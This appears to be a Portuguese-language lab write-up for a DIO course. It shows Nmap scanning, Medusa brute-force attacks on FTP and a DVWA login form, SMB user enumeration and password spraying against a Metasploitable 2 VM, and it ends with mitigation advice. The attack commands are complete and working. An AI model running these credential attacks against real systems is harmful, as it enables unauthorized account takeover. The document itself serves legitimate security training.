# Simulação de Ataques de Força Bruta e Password Spraying com Kali Linux e Medusa

> [!WARNING]
> **Aviso Ético:** Todos os testes e comandos documentados neste projeto foram realizados exclusivamente para fins educacionais em um ambiente de laboratório isolado (máquinas virtuais em rede *Host-Only*), seguindo as boas práticas de segurança da informação. Nunca execute testes sem autorização.

---

## 1. Objetivo do Projeto
Projeto prático desenvolvido para o desafio de Cibersegurança da **DIO (Digital Innovation One)** com foco em:
- Configurar um ambiente controlado de auditoria no VirtualBox (Kali Linux + Metasploitable 2);
- Executar varredura de portas e identificação de serviços com **Nmap**;
- Simular ataques de **Força Bruta** (FTP e formulário Web/DVWA) e **Password Spraying** (SMB com enumeração de usuários) usando o **Medusa**;
- Validar os acessos obtidos após cada teste;
- Propor medidas de mitigação e endurecimento (*hardening*) para os serviços avaliados.

---

## 2. Arquitetura do Laboratório
- **Máquina Atacante:** Kali Linux (VirtualBox — rede *Host-Only*)
- **Máquina Alvo:** Metasploitable 2 / DVWA (VirtualBox — rede *Host-Only*)
- **IP do Alvo:** `192.168.56.101`

### Teste de conectividade e varredura inicial (Nmap)
Após validar conectividade via `ping 192.168.56.101`, foi executada uma varredura nas portas-alvo (`-n -Pn` para evitar atraso de resolução DNS em rede isolada):

```bash
nmap -n -Pn -sV -p 21,80,139,445 192.168.56.101
```

**Serviços identificados:**
- `21/tcp` — `vsftpd 2.3.4` (FTP)
- `80/tcp` — `Apache httpd 2.2.8` (HTTP / DVWA)
- `139/tcp` e `445/tcp` — `Samba smbd 3.X - 4.X` (SMB)

![Varredura Nmap](images/01-nmap.png)

---

## 3. Wordlists Utilizadas
Foram criadas wordlists simples e controladas na pasta [`wordlists/`](wordlists/):
- [`wordlists/users.txt`](wordlists/users.txt): `msfadmin`, `admin`, `user`, `postgres`, `service`
- [`wordlists/passwords.txt`](wordlists/passwords.txt): `123456`, `admin`, `password`, `msfadmin`, `toor`
- [`wordlists/smb_users.txt`](wordlists/smb_users.txt): `user`, `root`, `postgres`, `msfadmin`, `service`, `tomcat55`

---

## 4. Cenários Executados e Validação

### Cenário 1: Força Bruta em FTP (Porta 21)
Execução de ataque de dicionário combinando usuários e senhas contra o serviço `vsftpd`:

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

- **Resultado obtido:** `User: msfadmin | Password: msfadmin [SUCCESS]`
- **Validação de acesso:** conexão realizada com `ftp 192.168.56.101`, login confirmado (`230 Login successful.`) e listagem de diretório via `ls`.

![Força bruta em FTP e validação](images/02-ftp.png)

---

### Cenário 2: Automação de Tentativas em Formulário Web (DVWA)
Durante a análise inicial com `curl`, observou-se que `/dvwa/login.php` responde com redirecionamento HTTP `302 Found` (não aceito diretamente pelo módulo `web-form` do Medusa). Por isso, o ataque foi direcionado ao módulo de treino `/dvwa/vulnerabilities/brute/index.php` (método `GET`, resposta `200 OK`), passando o cookie de sessão obtido e o nível `security=low`:

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=f496757846e69cc43502300d027125d7; security=low" \
  -m DENY-SIGNAL:"Username and/or password incorrect." -f
```

- **Resultado obtido:** `User: admin | Password: password [SUCCESS]` (após testar corretamente todas as falhas anteriores sem falsos positivos).

![Automação web no DVWA com Medusa](images/03-dvwa.png)

---

### Cenário 3: Enumeração de Usuários e Password Spraying em SMB (Portas 139/445)
Diferente do força bruta tradicional, o *Password Spraying* testa **uma única senha comum** contra uma lista de usuários válidos para evitar bloqueio de contas (*account lockout*).

1. **Enumeração anônima de usuários com `enum4linux`:**
   ```bash
   enum4linux -U 192.168.56.101
   ```
   ![Enumeração SMB com enum4linux](images/04-smb-enum.png)

2. **Password Spraying com Medusa (`smbnt`):**
   ```bash
   medusa -h 192.168.56.101 -U wordlists/smb_users.txt -p "msfadmin" -M smbnt
   ```
   - **Resultado obtido:** `User: msfadmin | Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

3. **Validação de acesso aos compartilhamentos via `smbclient`:**
   ```bash
   smbclient -L //192.168.56.101 -U msfadmin%msfadmin --option='client min protocol=NT1'
   ```
   *(Uso de `NT1` para compatibilidade com o Samba legado/SMBv1 do ambiente de treino, reforçando a necessidade de desativar SMBv1 em produção).*

![Password Spraying em SMB e validação](images/05-smb-spraying.png)

---

## 5. Recomendações de Mitigação (Defesa)

| Serviço / Vetor | Risco Identificado | Recomendações de Mitigação |
| :--- | :--- | :--- |
| **FTP (21)** | Credenciais em texto claro e tentativas ilimitadas | Substituir FTP por **SFTP/FTPS**, desativar login anônimo, implantar **Fail2Ban** e aplicar política de senhas fortes. |
| **Web / DVWA (80)** | Ausência de limite de requisições e senha padrão (`admin/password`) | Aplicar **Rate Limiting** / bloqueio temporário por IP/conta, **CAPTCHA**, **MFA** (Autenticação Multifator), tokens anti-CSRF e troca imediata de credenciais padrão. |
| **SMB (139/445)** | Enumeração anônima de usuários, SMBv1 ativo e senha fraca | Desativar **SMBv1** (usar SMBv3 assinado/criptografado), bloquear enumeração anônima (`restrict anonymous`), restringir portas 139/445 via firewall, ativar **Account Lockout Policy** e monitorar falhas de logon (ex.: Event ID `4625`). |

---

## 6. Conclusão e Aprendizados
A prática demonstrou na prática como serviços legados, credenciais padrão e permissões anônimas permitem desde a descoberta de usuários até o acesso completo ao sistema. Além de dominar a operação do Nmap, `enum4linux`, `smbclient` e Medusa, o laboratório reforçou a importância da **defesa em profundidade**: nunca depender apenas da senha, mas combinar restrição de rede, bloqueio de tentativas, MFA e monitoramento contínuo.
